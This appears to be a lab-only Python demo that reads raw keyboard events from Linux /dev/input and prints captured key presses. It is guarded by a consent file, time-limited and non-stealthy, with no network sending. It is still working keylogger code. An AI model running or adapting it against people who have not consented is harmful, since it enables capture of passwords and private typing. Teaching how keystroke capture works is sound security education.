#!/usr/bin/env python3
"""
keystroke_capture_linux.py — Linux /dev/input alternative (LAB ONLY).

Demonstrates raw keyboard-event reading via /dev/input on Linux. Requires the
user to be in the 'input' group or have sudo, and must be run on your own lab VM.
Intentionally non-persistent and non-stealthy, like the Windows version.

Usage:
    sudo python keystroke_capture_linux.py --duration 15
"""

import argparse
import os
import select
import struct
import sys
import time
from pathlib import Path

# Same consent guard as the Windows demo
SCOPE_FILE = Path(os.path.join(os.path.dirname(os.path.abspath(__file__)),
                               "..", "lab", ".lab_consent"))
if not SCOPE_FILE.exists():
    sys.exit("[!] LAB-SCOPE GUARD: create lab/.lab_consent to confirm you are on "
             "your own lab VM before running.")

EV_KEY = 0x01
KEY_RELEASE = 0
KEY_PRESS = 1

# A tiny mapping of common scancodes to characters for the demo.
SCANMAP = {
    30: "a", 48: "b", 46: "c", 32: "d", 18: "e", 33: "f", 34: "g", 35: "h",
    23: "i", 36: "j", 37: "k", 38: "l", 50: "m", 49: "n", 24: "o", 25: "p",
    16: "q", 19: "r", 31: "s", 20: "t", 22: "u", 47: "v", 17: "w", 45: "x",
    21: "y", 44: "z", 57: " ", 28: "<enter>",
}


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("--duration", type=int, default=15)
    parser.add_argument("--device", default="/dev/input/event0")
    args = parser.parse_args()

    if not os.path.exists(args.device):
        sys.exit(f"[!] {args.device} not found. Enumerate /dev/input/event* and pick "
                 "your keyboard (see lab/README.md).")

    print(f"[*] Reading {args.device} for {args.duration}s. LAB ONLY.")
    start = time.time()
    with open(args.device, "rb") as fh:
        while time.time() - start < args.duration:
            r, _, _ = select.select([fh], [], [], 0.2)
            if not r:
                continue
            # struct input_event: 2x long(sec,usec) + ushort(type) + ushort(code) + int(value)
            data = fh.read(struct.calcsize("llHHi"))
            if len(data) < struct.calcsize("llHHi"):
                continue
            sec, usec, etype, code, value = struct.unpack("llHHi", data)
            if etype == EV_KEY and value == KEY_PRESS:
                ch = SCANMAP.get(code, f"<{code}>")
                print(f"    key: {ch}")
    print("[*] Done.")


if __name__ == "__main__":
    main()
